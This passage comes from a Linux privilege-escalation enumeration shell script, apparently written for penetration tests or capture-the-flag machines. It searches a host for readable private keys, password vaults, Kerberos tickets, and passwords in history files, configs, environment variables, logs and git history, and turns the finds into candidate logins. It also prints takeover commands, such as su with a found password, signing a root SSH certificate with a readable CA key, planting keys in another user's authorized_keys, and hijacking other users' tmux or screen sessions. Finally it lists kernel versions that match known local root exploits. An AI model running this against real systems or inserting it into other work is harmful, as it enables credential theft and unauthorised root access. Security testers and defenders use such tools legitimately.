      [ -e "$p" ] && [ ! -s "$p" ] && continue;;
  esac
  case $p in
    */key[34].db) ;;
    *.db) [ "$r" = r ] && ! head -c 15 "$p" 2>/dev/null | grep -aq '^SQLite format 3' && { ndb=$(( ndb + 1 )); continue; };;
  esac
  printf '%s\t%s\n' "$r" "$p" >> "$W/names2"
done < "$W/names1"
# one line per file; more than 6 backups, databases, captures or documents in one folder become one line
awk -F '\t' '
  function kind(b) {
    if (b ~ /^(local|proof|user|root)[.]txt$/) return "1 flag"
    if (b ~ /^id_(rsa|dsa|ecdsa|ed25519)$|[.](pem|ppk|key|pfx|p12|jks|keystore|keytab|kdbx|kdb|ovpn|gpg|pgp|asc)$|^krb5cc_|^authorized_keys$|^[.]vault-token$|^[.]google_authenticator$|^logins[.]json$|^key[34][.]db$/) return "2 key or vault"
    if (b ~ /_history$|^[.]viminfo$|^[.]lesshst$/) return "3 history"
    if (b ~ /[.](bak|backup|old|orig|save|swp|zip|7z|rar|tar|tgz|gz|bz2|sql|dit|vmdk|vhd|vhdx)$|^(shadow|gshadow|passwd[.])/) return "5 backup or archive"
    if (b ~ /[.](sqlite|sqlite3|db|mdb)$/) return "6 database"
    if (b ~ /[.](pcap|pcapng|cap)$/) return "7 capture"
    if (b ~ /[.](doc|docx|xls|xlsx|ppt|pptx|odt|ods|pdf|csv)$/) return "8 document"
    return "4 config or secret name"
  }
  { b = $2; sub(/.*\//, "", b); d = $2; sub(/\/[^\/]*$/, "", d); k = kind(b); key = k "\t" $1 "\t" d
    n[key]++; if (n[key] <= 6) eg[key] = eg[key] (n[key] > 1 ? ", " : "") b
    row[NR] = k "\t" $1 "\t" $2; rk[NR] = key; bulk[NR] = (k ~ /^[5678]/); pair[NR] = (k ~ /^[58]/) }
  END { for (i = 1; i <= NR; i++) { key = rk[i]
      if (bulk[i] && (n[key] > 6 || (pair[i] && n[key] > 1))) { if (!(key in done)) { done[key] = 1; print key "\t" eg[key] (n[key] > 6 ? " and " (n[key] - 6) " more" : "") } }
      else print row[i] } }' "$W/names2" | sort > "$W/loot"
last=; : > "$W/pub"
grep "$TAB"'r'"$TAB" "$W/loot" | while IFS="$TAB" read -r k r p x; do
  [ "$k" = "$last" ] || { det "-- ${k#* }, readable:"; last=$k; }
  [ -n "$x" ] && { mid "$p/: $x"; continue; }
  case $k in
    2*) if grep -qsE "$KEYRX" "$p"; then
          e=; grep -qsE 'ENCRYPTED|Proc-Type' "$p" && e=' (passphrase: ssh2john, then crack)'
          if [ -O "$p" ]; then mid "private key of this user: $p$e"; else hi 'SSH private key' "private key you can read: $p$e  ($(ls -ld "$p" 2>/dev/null | awk '{print $3}') owns it: ssh -i with each user name)"; fi
        else case $p in
          *.kdbx|*.kdb) hi 'KeePass vault' "KeePass vault: $p (keepass2john, then crack)";;
          *.keytab|*krb5cc_*) hi 'Kerberos ticket or keytab' "Kerberos material: $p";;
          *.ppk) hi 'PuTTY .ppk key' "PuTTY private key: $p (puttygen $p -O private-openssh -o id_rsa)";;
          */logins.json) mid "browser saved logins: $p (firefox_decrypt on the profile folder)";;
          */key[34].db|*authorized_keys) det "  $p";;
          *.pem|*.asc|*.gpg|*.pgp)
            if grep -qsE 'BEGIN (TRUSTED |X509 )?CERTIFICATE|BEGIN ([A-Z0-9]+ )*PUBLIC KEY|BEGIN DH PARAMETERS' "$p"; then printf '%s\n' "$p" >> "$W/pub"
            else case $p in */pubring.*|*/trustdb.gpg|*/trusted.gpg) printf '%s\n' "$p" >> "$W/pub";; *) mid "$p (no PEM private key inside: an encrypted file or a key ring)";; esac; fi;;
          *) mid "$p";; esac; fi;;
    3*) n=$(grep -ciE 'pass|pwd|secret|token|sshpass|mysql|psql|su |sudo |ssh |ftp |curl .*-u|htpasswd|KEY=' "$p" 2>/dev/null)
        [ "${n:-0}" -gt 0 ] && { mid "$p: $n lines worth reading:"; grep -iE 'pass|pwd|secret|token|sshpass|mysql|psql|su |sudo |ssh |ftp |curl .*-u|htpasswd|KEY=' "$p" 2>/dev/null | cut -c1-160 | awk '!s[$0]++' | rows 6; }
        # a single word on a line by itself right after a sudo/su/ssh command: a password typed at the wrong prompt
        grep -iE 'sshpass +-p[^ ]|mysql.* -p[^ ]| -p[A-Za-z0-9]{4,}' "$p" 2>/dev/null | grep -oiE -- '-p[^ ]+' | sed 's/^-p//' | awk '!s[$0]++' | while read -r w; do cand "$p (a -p flag)" "$w"; done
        awk 'prev ~ /(^|[ \/])(sudo|su|ssh|mysql|psql|passwd|login|mongo|smbclient)([ ]|$)/ && NF == 1 && length($1) >= 6 && $1 !~ /[\/=]/ { print $1 } { prev = $0 }' "$p" 2>/dev/null | awk '!s[$0]++' | while read -r w; do
          command -v "$w" >/dev/null 2>&1 || { mid "$p: '$w' stands alone after a login command (a password typed at the wrong prompt?)"; cand "$p (typed after a login command)" "$w"; }
        done;;
    4*) n=0; istext "$p" && n=$(grep -ciE "(pass|pwd|secret|token|api_?key)[a-z_]*[\"$SQ ]*(=>|[:=])" "$p" 2>/dev/null)
        if [ "${n:-0}" -gt 0 ]; then mid "$p:"; grep -iE "(pass|pwd|secret|token|api_?key|user|host)[a-z_]*[\"$SQ ]*(=>|[:=])" "$p" 2>/dev/null | grep -vE '^[[:space:]]*(#|//|\*|;)' | cut -c1-160 | rows 4; else mid "$p"; fi;;
    1*|5*|6*|7*) mid "$p  ($(ls -ld "$p" 2>/dev/null | awk '{print $3 ":" $4, $5 " bytes"}'))";;
    *) inf "  $p";;
  esac
done
[ -s "$W/pub" ] && det "-- $(wc -l < "$W/pub") readable .pem, .asc and .gpg files hold a certificate or a public key only: not listed"
[ "$ndb" -gt 0 ] && det "-- $ndb readable .db files are not SQLite (a program's own data format): not listed"
n=$(grep -c "$TAB"'-'"$TAB" "$W/loot"); [ "$n" -gt 0 ] && { inf "-- $n more exist that you cannot read yet (another user's loot):"; grep "$TAB"'-'"$TAB" "$W/loot" | cut -f3,4 | tr '\t' ' ' | rows 8; }
det "-- private keys by content, under any file name:"
T 180 grep -rlsE "$KEYRX" /home /root /etc /opt /srv /var/www /var/backups /var/lib /tmp /var/tmp /mnt /media /usr/local 2>/dev/null | grep -vE "$NOISE|/etc/ssl/|/snakeoil" | while read -r p; do
  cut -f2 "$W/names" | grep -qxF "$p" && continue
  if [ -O "$p" ]; then mid "private key of this user inside $p"; else hi 'SSH private key' "private key inside $p  ($(ls -ld "$p" 2>/dev/null | awk '{print $3}') owns it)"; fi
done
# /etc/profile.d is read too: a file a package owns there is left out (its "password" lines are examples)
printf '%s
' '/nonexistent-lc:' > "$W/pdo"; for f in /etc/profile.d/*; do [ -f "$f" ] && owned "$f" && printf '%s:
' "$f" >> "$W/pdo"; done
PWRX="(db_?pass(word)?|password|passwd|pwd|secret|api_?key|auth_?token)[\"$SQ ]*(=>|[:=])[\"$SQ ]*[^\"$SQ ;,)]{4,}"
# passwords on a command line, in a URL, or in a PHP define()
CMRX="sshpass +-p|mysql(dump)? [^|;]* -p[A-Za-z0-9]|--password[= ][^ \$]|://[^/:@ \$]+:[^/:@ \$]+@|define[(] *[\"$SQ][A-Za-z_]*(PASS|PWD|SECRET|KEY)[A-Za-z_]*[\"$SQ] *, *[\"$SQ][^\"$SQ]"
# not a secret: comments, form fields, values that are a keyword, a variable or a call
EXRX=":[0-9]+:[[:space:]]*(#|//|[*]|;|<!--)|password[_ ]?(field|label|hint|reset|policy|length|min|max|confirm)|[\$]_(POST|GET|REQUEST)|getenv|input[[]|<input|getpass|lock_passwd|passwd:[[:space:]]+(files|compat|db|sss|systemd)|(=>|[:=])[[:space:]]*[\"$SQ]?(true|false|yes|no|none|null|nil|required|optional|password|passwd)[\"$SQ]?[[:space:]]*[,;)]?[[:space:]]*\$|(=>|[:=])[[:space:]]*[\"$SQ]?([\$%<{]|self[.]|options[.]|args[.]|os[.]|process[.]|config[.]|request[.]|params)|(=>|[:=])[[:space:]]*(none|null|nil|true|false)[,) ]"
T 180 find /var/www /srv /opt /app /data /usr/local/www /usr/local/etc /etc /home -type f -size -300k \( -name '*.php' -o -name '*.conf' -o -name '*.cnf' -o -name '*.config' -o -name '*.cfg' -o -name '*.ini' -o -name '*.yml' -o -name '*.yaml' -o -name '*.json' -o -name '*.xml' -o -name '*.env' -o -name '.env' -o -name '*.properties' -o -name '*.py' -o -name '*.rb' -o -name '*.js' -o -name '*.sh' -o -name '*.txt' -o -name '*.inc' -o -name '*.pl' \) ! -path '*/node_modules/*' ! -path '*/vendor/*' ! -path '*/site-packages/*' ! -path '*/venvs/*' ! -path '/etc/ssl/*' ! -path '/etc/apparmor.d/*' ! -path '/etc/ImageMagick*' ! -path '*/.cache/*' ! -path '*/.mozilla/*' ! -path '*/dist/*' ! -name '*.min.js' -exec grep -HinE "$PWRX|$CMRX" {} + 2>/dev/null |
  grep -viE "$EXRX" | grep -vF -f "$W/pdo" | cut -c1-200 |
  awk -v q="$SQ" -v cm="$CMRX" '
    BEGIN { c = "[^\"" q "$<>{} ]"; lit = "(=>|[:=])[ \t]*[\"" q "]" c c c c }
    { f = $0; sub(/:[0-9]+:.*/, "", f) }
    f ~ /[.](py|rb|js|pl|sh|php|inc)$/ && $0 !~ lit && $0 !~ cm { next }
    { n[f]++; if (n[f] <= 8) print; else more[f]++ }
    END { for (f in more) print f ": ... " more[f] " more lines" }' | cap 150 > "$W/pw"
[ -s "$W/pw" ] && { inf "-- password lines (3 per file, 12 in all, the rest in the lists file):"; pwrows < "$W/pw"; }
# J12 and N4 feed: the value of each password line is a candidate; when a local account with a shell owns the file
# or stands next to the password, say so as a direct route (read from the file: the script tries no password)
[ -s "$W/pw" ] && while IFS= read -r l; do
  fp=$(printf '%s' "$l" | sed 's/:[0-9]*:.*//')
  pv=$(printf '%s' "$l" | sed -E "s/.*(=>|[:=])[[:space:]]*[\"'$SQ]?//; s/[\"'$SQ].*//; s/[[:space:]].*//" | head -c 60)
  cand "$fp" "$pv"
  un=$(printf '%s' "$l" | grep -oiE "(user(name)?|login|db_?user)[\"$SQ ]*(=>|[:=])[\"$SQ ]*[A-Za-z_][A-Za-z0-9_.-]*" | sed -E "s/.*(=>|[:=])[\"'$SQ ]*//" | head -1)
  [ -n "$un" ] && printf '%s ' "$SHUSERS" | grep -qw "$un" && [ -n "$pv" ] && hi 'Password next to an account' "password '$pv' sits next to the account $un in $fp: su $un"
  fo=$(ls -ld "$fp" 2>/dev/null | awk '{print $3}')
  [ -n "$fo" ] && [ "$fo" != "$me" ] && printf '%s ' "$SHUSERS" | grep -qw "$fo" && [ -n "$pv" ] && mid "password '$pv' is in $fp, owned by the account $fo: try su $fo"
  # the account on another line of the same file (DB_USER above DB_PASSWORD): a pair to try, read from the file
  if [ -n "$pv" ] && [ -r "$fp" ]; then
    grep -oiE "(user(name)?|login|db_?user)[\"$SQ ]*(=>|[:=])[\"$SQ ]*[A-Za-z_][A-Za-z0-9_.-]*" "$fp" 2>/dev/null | sed -E "s/.*(=>|[:=])[\"'$SQ ]*//" | awk '!s[$0]++' | head -5 | while read -r fu; do
      [ "$fu" = "$un" ] || [ "$fu" = "$fo" ] || [ "$fu" = "$me" ] && continue
      printf '%s ' "$SHUSERS" | grep -qw "$fu" && mid "password '$pv' is in $fp, which also names the account $fu: try su $fu"
    done
  fi
done < "$W/pw"
env 2>/dev/null | grep -iE 'pass|pwd|secret|token|api|cred|aws_|key=' | grep -vE '^(LS_COLORS|SSH_AUTH_SOCK|GPG_|XDG_|_=|PWD=|OLDPWD=)' | while read -r l; do mid "environment: $l"; cand "your environment" "${l#*=}"; done
for f in /var/mail/* /var/spool/mail/*; do [ -f "$f" ] && [ -r "$f" ] && [ -s "$f" ] && mid "mail you can read: $f ($(wc -c < "$f") bytes)"; done
# git repositories: one line each, or one line for a folder that holds more than 3 of them
grep -vE '^/(usr|var/lib)/' "$W/git" > "$W/gitr"
sed 's#/[.]git$##' "$W/gitr" | awk '
  { d = $0; sub(/\/[^\/]*$/, "", d); if (d == "") d = "/"; n[d]++; b = $0; sub(/.*\//, "", b)
    if (n[d] <= 4) eg[d] = eg[d] (n[d] > 1 ? ", " : "") b; row[NR] = $0; dir[NR] = d }
  END { for (i = 1; i <= NR; i++) { d = dir[i]
      if (n[d] > 3) { if (!(d in done)) { done[d] = 1; print d "/: " n[d] " git repositories, such as " eg[d] } }
      else print "git repository: " row[i] } }' | while read -r l; do mid "$l"; done
while read -r g; do
  grep -sE 'url = .*://[^/]*:[^/]*@' "$g/config" | while read -r l; do hi 'Secret in git' "credentials in $g/config: $l"; done
done < "$W/gitr"
# the history keeps what a later commit removed; a repository of another owner needs safe.directory (git 2.35.2 and later)
GSRX="^[-+].*(pass(word|wd)?|pwd|secret|token|api_?key)[A-Za-z_]*[\"$SQ ]*(=>|[:=])[ ]*[\"$SQ]?[^\"$SQ ;,)(\$]{3,}"
while read -r g; do
  have git || break
  d=${g%/.git}
  T 20 git --no-pager -c safe.directory='*' -C "$d" log -p --all 2>/dev/null | grep -iE "$GSRX" | grep -vE '^(\+\+\+|---) ' | grep -viE "$EXRX" | cut -c1-160 | awk '!s[$0]++' | cap 6 > "$W/gl"
  [ -s "$W/gl" ] && { hi 'Secret in git' "secret in the git history of $d (a removed line counts too): git -c safe.directory='*' -C $d log -p"; ind < "$W/gl"; }
done < "$W/gitr"
[ -s "$W/gitr" ] && inf "for each repository: git -c safe.directory='*' -C <folder> log -p | grep -iE 'pass|secret|token' (plain git log refuses a repository of another owner: dubious ownership)"
det "-- logs you can read:"
T 60 grep -rhsE '(password|passwd|pwd)=[^ ]|COMMAND=.*(pass|sshpass|mysql .* -p)' /var/log 2>/dev/null | grep -v '^Binary file' | cut -c1-200 | awk '!s[$0]++' | cap 12 | while read -r l; do mid "log line: $l"; done
iu=$(T 30 grep -rhsoE 'Failed password for invalid user [^ ]+|Invalid user [^ ]+' /var/log 2>/dev/null | awk '{print $NF}' | sort -u | cap 12 | tr '\n' ' ')
[ -n "$iu" ] && mid "names typed at the SSH login prompt (a password typed in the name field shows here): $iu"
[ -r /etc/krb5.keytab ] && [ "$myuid" != 0 ] && hi 'Kerberos ticket or keytab' "you can read /etc/krb5.keytab: the machine account key"
for f in /var/lib/sss/db/*.ldb /var/lib/sss/secrets/*; do [ -f "$f" ] && [ -r "$f" ] && [ "$myuid" != 0 ] && hi 'SSSD cache' "SSSD cache you can read: $f (tdbdump, then crack the cached hashes)"; done
KRLM=$(sed -n 's/^[[:space:]]*default_realm[[:space:]]*=[[:space:]]*//p' /etc/krb5.conf 2>/dev/null | head -1)
if [ -d /etc/sssd ] || have realm || { [ -n "$KRLM" ] && [ "$KRLM" != ATHENA.MIT.EDU ]; }; then
  inf "this host knows a Kerberos realm (${KRLM:-see /etc/sssd}): look for keytabs and ticket caches (klist, /tmp/krb5cc_*), /etc/sssd"
fi
# sshd keeps the first value it reads, and Include reads the drop-ins where the line stands
sshcf() { for f in "$@"; do [ -f "$f" ] || continue; [ -r "$f" ] || { printf 'UNREAD %s\n' "$f"; continue; }; while read -r k v; do case $k in [Ii]nclude) for i in $v; do case $i in /*) ;; *) i=/etc/ssh/$i;; esac; sshcf $i; done;; *) printf '%s %s\n' "$k" "$v";; esac; done < "$f"; done; }
sshcf /etc/ssh/sshd_config > "$W/sshd"
ur=$(sed -n 's/^UNREAD //p' "$W/sshd" | tr '\n' ' '); [ -n "$ur" ] && inf "sshd: you cannot read $ur(a value set there comes first, a password login may still work)"
grep -iE '^(PermitRootLogin|PasswordAuthentication|PubkeyAuthentication|AuthorizedKeysFile|AuthorizedKeysCommand|TrustedUserCAKeys|AuthorizedPrincipalsFile|AuthorizedPrincipalsCommand|AllowUsers|AllowGroups|DenyUsers|DenyGroups|PermitEmptyPasswords|AllowAgentForwarding|AllowTcpForwarding|GatewayPorts|PermitTunnel|PermitUserEnvironment|ChrootDirectory|ForceCommand|StrictModes|UsePAM|Match) ' "$W/sshd" | awk '!s[tolower($1)]++' | while read -r l; do inf "sshd: $l"; done
grep -qiE '^PermitEmptyPasswords[[:space:]]+yes' "$W/sshd" && mid "sshd permits empty passwords: an account with an empty password logs in over SSH"
grep -qiE '^PermitUserEnvironment[[:space:]]+yes' "$W/sshd" && mid "sshd PermitUserEnvironment yes: ~/.ssh/environment sets LD_PRELOAD for your own logins (a ForceCommand or a restricted shell falls)"
[ -f /etc/nologin ] && inf "/etc/nologin exists, only root logs in: $(head -c 120 /etc/nologin)"
[ -r /etc/securetty ] && det "/etc/securetty limits where root logs in"
for f in /etc/motd /etc/issue /etc/issue.net; do [ -s "$f" ] && ! owned "$f" && grep -qiE 'pass|user|login|key|maint|admin' "$f" 2>/dev/null && mid "$f talks about logins: $(tr '\n' ' ' < "$f" | cut -c1-160)"; done
for f in /etc/ssh/ssh_host_*_key; do [ -r "$f" ] && [ "$myuid" != 0 ] && mid "you can read the SSH host key $f (impersonate this server)"; done
# user certificates: the private half of a trusted CA key signs a certificate for any account it lists
for ca in $(awk 'tolower($1) == "trustedusercakeys" {print $2}' "$W/sshd"); do
  case $ca in /*) ;; *) ca=/etc/ssh/$ca;; esac
  [ -r "$ca" ] || continue
  for k in "${ca%.pub}" $(cut -f2 "$W/names" 2>/dev/null | grep -E '(_ca|ca_|/ca)[^/]*$|[.]key$' | head -20); do
    [ -f "$k" ] && [ -r "$k" ] && grep -qsE "$KEYRX" "$k" || continue
    pk=$(ssh-keygen -y -f "$k" 2>/dev/null | awk '{print $2}'); [ -n "$pk" ] && grep -qF "$pk" "$ca" || { [ "$k" = "${ca%.pub}" ] || continue; }
    hi 'SSH user CA key' "you can read $k, the private key of the SSH user CA $ca: ssh-keygen -t ed25519 -f k; ssh-keygen -s $k -I x -n root,$me -V +1d k.pub; ssh -i k root@localhost"
  done
done
pf=$(awk 'tolower($1) == "authorizedprincipalsfile" {print $2}' "$W/sshd" | head -1); [ -n "$pf" ] && inf "AuthorizedPrincipalsFile $pf: $(for u in root $SHUSERS; do f=$(printf '%s' "$pf" | sed "s#%u#$u#g; s#%h#$(uhome "$u")#g"); case $f in /*) ;; *) f=$(uhome "$u")/$f;; esac; [ -r "$f" ] && printf '%s: %s; ' "$u" "$(tr '\n' ' ' < "$f")"; done)"
# AuthorizedKeysFile targets of every account: a file you can write or create there takes your key
for akf in $(awk 'tolower($1) == "authorizedkeysfile" {for (i = 2; i <= NF; i++) print $i}' "$W/sshd" | sort -u); do
  case $akf in none) continue;; esac
  for u in root $SHUSERS; do
    [ "$u" = "$me" ] && continue
    h=$(uhome "$u"); f=$(printf '%s' "$akf" | sed "s#%u#$u#g; s#%h#$h#g; s#%%#%#g"); case $f in /*) ;; *) f=$h/$f;; esac
    if [ -e "$f" ]; then [ -w "$f" ] && [ "$myuid" != 0 ] && hi 'Writable authorized_keys' "you can write $f, an AuthorizedKeysFile of $u: add your key, ssh $u@localhost"
    else e=${f%/*}; while [ -n "$e" ] && [ ! -d "$e" ]; do e=${e%/*}; done; [ -n "$e" ] && [ -w "$e" ] && [ ! -k "$e" ] && [ "$myuid" != 0 ] && hi 'Writable authorized_keys' "$f (AuthorizedKeysFile of $u) does not exist and you can write $e: create it with your key, ssh $u@localhost"; fi
  done
done
ac=$(awk 'tolower($1) == "authorizedkeyscommand" {print $2}' "$W/sshd" | head -1); [ -n "$ac" ] && chk "$ac" "sshd AuthorizedKeysCommand"
# weak Debian keys (CVE-2008-0166): only a key made on a 2006-2008 Debian or Ubuntu OpenSSL is weak
if have ssh-vulnkey; then T 20 ssh-vulnkey -a 2>/dev/null | grep -i 'COMPROMISED' | cap 5 | while read -r l; do hi 'Debian weak SSH key' "weak Debian key (CVE-2008-0166): $l"; done
else
  for f in /root/.ssh/authorized_keys /home/*/.ssh/authorized_keys /home/*/.ssh/*.pub /etc/ssh/ssh_host_*_key.pub; do
    [ -r "$f" ] || continue
    fy=$(date -r "$f" +%Y%m 2>/dev/null); have ssh-keygen || break
    ssh-keygen -lf "$f" 2>/dev/null | awk '($1 == 1024 && $NF ~ /DSA/) || ($1 == 2048 && $NF ~ /RSA/) || ($1 == 4096 && $NF ~ /RSA/) {print $1, $2, $NF}' | while read -r l; do
      [ -n "$fy" ] && [ "$fy" -ge 200609 ] && [ "$fy" -le 200805 ] && ker "SSH key in $f ($l) dates from the weak Debian OpenSSL time: look its fingerprint up in the debian-ssh lists"
    done
  done
fi
# agents: forwarding on, your own agent's keys, and hosts this account talks to
for f in /etc/ssh/ssh_config /etc/ssh/ssh_config.d/*.conf /home/*/.ssh/config /root/.ssh/config; do
  [ -r "$f" ] && grep -qiE '^[[:space:]]*ForwardAgent[[:space:]]+yes' "$f" 2>/dev/null && mid "ForwardAgent yes in $f: an agent socket of that user on a host you hold gives its keys (SSH_AUTH_SOCK=/tmp/ssh-*/agent.N ssh-add -l)"
done
[ -n "$SSH_AUTH_SOCK" ] && { ak=$(T 3 ssh-add -l 2>/dev/null | cap 3); [ -n "$ak" ] && mid "your ssh agent holds keys (ssh to other hosts with them): $ak"; }
oh=$( { awk '{print $1}' "$HOME/.ssh/known_hosts" 2>/dev/null | grep -v '^|' | tr ',' '\n'; sed -n 's/^[[:space:]]*Host\(Name\)\{0,1\}[[:space:]]\{1,\}//p' "$HOME/.ssh/config" 2>/dev/null; grep -hoE 'ssh [^|;&]*@[A-Za-z0-9._-]+' "$HOME"/.*_history 2>/dev/null | sed 's/.*@//'; } | grep -vE '^(\*|localhost|127[.])' | sort -u | head -15 | tr '\n' ' ')
[ -n "$oh" ] && inf "other hosts this account talks to: $oh"
# screen and tmux: your own detached sessions, and a session socket of another account that you can use
have screen && { sl=$(T 3 screen -ls 2>/dev/null | grep -E '[(](Detached|Attached)[)]' | cap 5); [ -n "$sl" ] && { mid "your screen sessions (one may hold a root shell or typed passwords): screen -r"; printf '%s\n' "$sl" | ind; }; }
have tmux && { tl=$(T 3 tmux ls 2>/dev/null | cap 5); [ -n "$tl" ] && { mid "your tmux sessions: tmux attach -t <name>"; printf '%s\n' "$tl" | ind; }; }
for s in /run/screen/S-*/* /var/run/screen/S-*/* /tmp/screens/S-*/* /tmp/tmux-*/*; do
  [ -S "$s" ] && [ ! -O "$s" ] && [ -r "$s" ] && [ -w "$s" ] && [ "$myuid" != 0 ] || continue
  case $s in *tmux*) hi 'Session socket of another user' "tmux socket of $(ls -ld "$s" | awk '{print $3}') is open to you: tmux -S $s attach";; *) hi 'Session socket of another user' "screen session of $(ls -ld "$s" | awk '{print $3}') is open to you: screen -x $(ls -ld "$s" | awk '{print $3}')/${s##*/}";; esac
done
awk -F '\t' '$2 ~ /tmux.* -S |screen.* -(S|x) / {print $1 "\t" $2}' "$W/psx" | while IFS="$TAB" read -r u a; do
  sp=$(printf '%s\n' "$a" | sed -n 's/.* -S \([^ ]*\).*/\1/p'); [ -n "$sp" ] || continue
  case $a in *tmux*) [ -S "$sp" ] && [ -r "$sp" ] && [ -w "$sp" ] && [ "$myuid" != 0 ] && hi 'Session socket of another user' "tmux server of $u uses the socket $sp, which is open to you: tmux -S $sp attach";; esac
done
if [ -u "$(command -v screen 2>/dev/null)" ]; then for u in root $SHUSERS; do T 3 screen -ls "$u/" 2>/dev/null | grep -qE 'Multi|[(](Detached|Attached)' && mid "multiuser screen sessions of $u: screen -x $u/<session>"; done; fi

sec "14. Kernel and software versions (a range match only: the distribution may have patched it)"
UB=0; case $OSID in ubuntu*) UB=1;; esac
# a kernel range match is a detail line; the names are one [k] line below the table
: > "$W/kr"
krl() { printf '%s\n' "$1" >> "$W/kr"; printf '%s%s[k]  kernel %s: %s%s\n' "$DM" "$cY" "$KV" "$1" "$c0"; }
kr() { vin "$KV" "$1" "$2" && krl "$3"; }
kr 2.6.22 4.8.3 "Dirty COW CVE-2016-5195 (EDB 40839 passwd, 40616 SUID)"
if vin "$KV" 5.8 5.16.11; then
  case $KV in 5.15.*) vlt "$KV" 5.15.25 || DP=0;; 5.10.*) vlt "$KV" 5.10.102 || DP=0;; esac
  [ "$DP" = 0 ] || krl "Dirty Pipe CVE-2022-0847"
fi
kr 2.6.19 5.12 "netfilter CVE-2021-22555 (needs user namespaces)"
kr 5.1 5.16.2 "fs_context CVE-2022-0185 (needs user namespaces)"
kr 3.17 5.19.2 "cls_route CVE-2022-2588 (needs user namespaces)"
kr 5.8 5.18.11 "nf_tables CVE-2022-34918"
kr 5.11 6.2 "OverlayFS and FUSE CVE-2023-0386"
kr 5.14 6.6.15 "nf_tables CVE-2024-1086 (needs user namespaces)"
kr 3.13 6.4.4 "nftables CVE-2023-35001"
kr 4.10 5.1.17 "PTRACE_TRACEME CVE-2019-13272 (needs a polkit agent session)"
kr 4.15 4.19.2 "user namespace CVE-2018-18955"
kr 4.4 4.14.9 "eBPF CVE-2017-16995 (EDB 44298, 45010)"
kr 3.2 4.10.6 "AF_PACKET CVE-2017-7308"
kr 3.2 4.8.13 "AF_PACKET race CVE-2016-8655"
kr 2.6.18 4.9.11 "DCCP double free CVE-2017-6074"
kr 3.8 4.4.1 "keyring CVE-2016-0728"
kr 2.6.39 3.2.2 "mempodipper CVE-2012-0056"
kr 2.6.37 3.8.9 "perf_swevent CVE-2013-2094 (semtex, EDB 25444)"
kr 2.6.30 2.6.36.1 "RDS CVE-2010-3904 (EDB 15285)"
kr 2.6.0 2.6.31 "sock_sendpage CVE-2009-2692"
[ "$UB" = 1 ] && case $KR in 4.4.0-[0-9]-*|4.4.0-1[0-9]-*|4.4.0-2[01]-*) ker "kernel $KR: Ubuntu 16.04 BPF double put (EDB 39772)";; esac
case $OSID in "ubuntu 9."*|"ubuntu 10.04"*) ker "$OSID: PAM motd CVE-2010-0832 (EDB 14339), ~/.cache/motd.legal-displayed marks the old module";; esac
[ "$UB" = 1 ] && kr 3.13 3.19.1 "Ubuntu OverlayFS CVE-2015-1328 (EDB 37292)"
[ "$UB" = 1 ] && kr 3.13 5.11 "Ubuntu OverlayFS CVE-2021-3493"
[ "$UB" = 1 ] && kr 5.4 6.2.1 "Ubuntu GameOver(lay) CVE-2023-2640 and CVE-2023-32629"
grep -qsE 'authencesn|algif_aead' /proc/crypto /proc/modules && kr 4.14 6.18.22 "Copy Fail CVE-2026-31431 (AF_ALG is loaded; range as published by LinEnum-ng)"
[ -s "$W/kr" ] && ker "kernel $KV: in the range of $(( $(wc -l < "$W/kr") )) exploits, the distribution may have patched it (last resort): $(sed 's/ ([^)]*)//g' "$W/kr" | awk '{ o = o (NR > 1 ? "; " : "") $0 } END { print o }')"
GL=$(ldd --version 2>/dev/null | awk 'NR == 1 {print $NF}'); [ -n "$GL" ] && vin "$GL" 2.34 2.39 && ker "glibc $GL: Looney Tunables CVE-2023-4911"
uc=$(cat /proc/sys/kernel/unprivileged_userns_clone 2>/dev/null); mu=$(cat /proc/sys/user/max_user_namespaces 2>/dev/null)
det "user namespaces: unprivileged_userns_clone=${uc:-not present}, max_user_namespaces=${mu:-?}"
if have needrestart; then nv=$(dpkg-query -W -f '${Version}' needrestart 2>/dev/null); [ -n "$nv" ] && vlt "$nv" 3.8 && ker "needrestart $nv: CVE-2024-48990 (runs as root on package installs)"; fi
if have docker; then dv=$(T 5 docker --version 2>/dev/null | sed -n 's/.*version \([0-9.]*\).*/\1/p'); [ -n "$dv" ] && vlt "$dv" 20.10.9 && ker "docker $dv: CVE-2021-41091 overlay2 folders readable (SUID from a container)"; fi
if have runc; then rv=$(T 5 runc --version 2>/dev/null | awk 'NR == 1 {print $3}'); case $rv in 1.0.0-rc[1-5]|0.*) ker "runc $rv: CVE-2019-5736";; esac; fi
have chkrootkit && case "$(T 5 chkrootkit -V 2>&1)" in *0.4[0-9]*) hi 'chkrootkit' "chkrootkit before 0.50: it runs /tmp/update as root (EDB 33899)";; esac
[ -d /var/log/below ] && [ -w /var/log/below ] && [ "$myuid" != 0 ] && hi 'below CVE-2025-27591' "/var/log/below is writable: CVE-2025-27591 symlink error_root.log to /etc/passwd"
ls /usr/lib/*/open-vm-tools/serviceDiscovery/scripts/get-versions.sh /usr/lib/open-vm-tools/serviceDiscovery/scripts/get-versions.sh >/dev/null 2>&1 && ker "open-vm-tools service discovery script present: CVE-2025-41244 when Aria Operations runs it"
det "the full kernel list comes from linux-exploit-suggester inside the linPEAS output"
# O6: the kernel's own protections in one line, and core_pattern that pipes to a program
rd() { cat "$1" 2>/dev/null || echo '?'; }
det "kernel protections: kptr_restrict=$(rd /proc/sys/kernel/kptr_restrict) dmesg_restrict=$(rd /proc/sys/kernel/dmesg_restrict) perf_event_paranoid=$(rd /proc/sys/kernel/perf_event_paranoid) unprivileged_bpf_disabled=$(rd /proc/sys/kernel/unprivileged_bpf_disabled) kexec_load_disabled=$(rd /proc/sys/kernel/kexec_load_disabled) protected_symlinks=$(rd /proc/sys/fs/protected_symlinks) protected_hardlinks=$(rd /proc/sys/fs/protected_hardlinks) suid_dumpable=$(rd /proc/sys/fs/suid_dumpable) lockdown=$(rd /sys/kernel/security/lockdown)"
cp=$(cat /proc/sys/kernel/core_pattern 2>/dev/null)
case $cp in '|'*) prog=${cp#|}; prog=${prog%% *}; mid "core_pattern pipes a crash to $prog: a crash runs it as root"; chk "$prog" "core_pattern handler";; esac
[ "$(cat /proc/sys/fs/suid_dumpable 2>/dev/null)" = 2 ] && mid "suid_dumpable=2: a SUID program's crash dump is written as root, readable where the core folder is writable"
# O8: a cloud host exposes instance credentials on the metadata address
VV=$( (systemd-detect-virt 2>/dev/null) || echo '?'); DMI=$(cat /sys/class/dmi/id/sys_vendor /sys/class/dmi/id/product_name 2>/dev/null | tr '\n' ' ')
case $DMI$VV in *[Aa]mazon*|*EC2*|*Google*|*GoogleCompute*|*Microsoft*Azure*|*DigitalOcean*|*OpenStack*|*[Aa]libaba*|*Oracle*Cloud*)
    mid "this looks like a cloud host ($DMI$VV): the metadata service holds instance credentials"
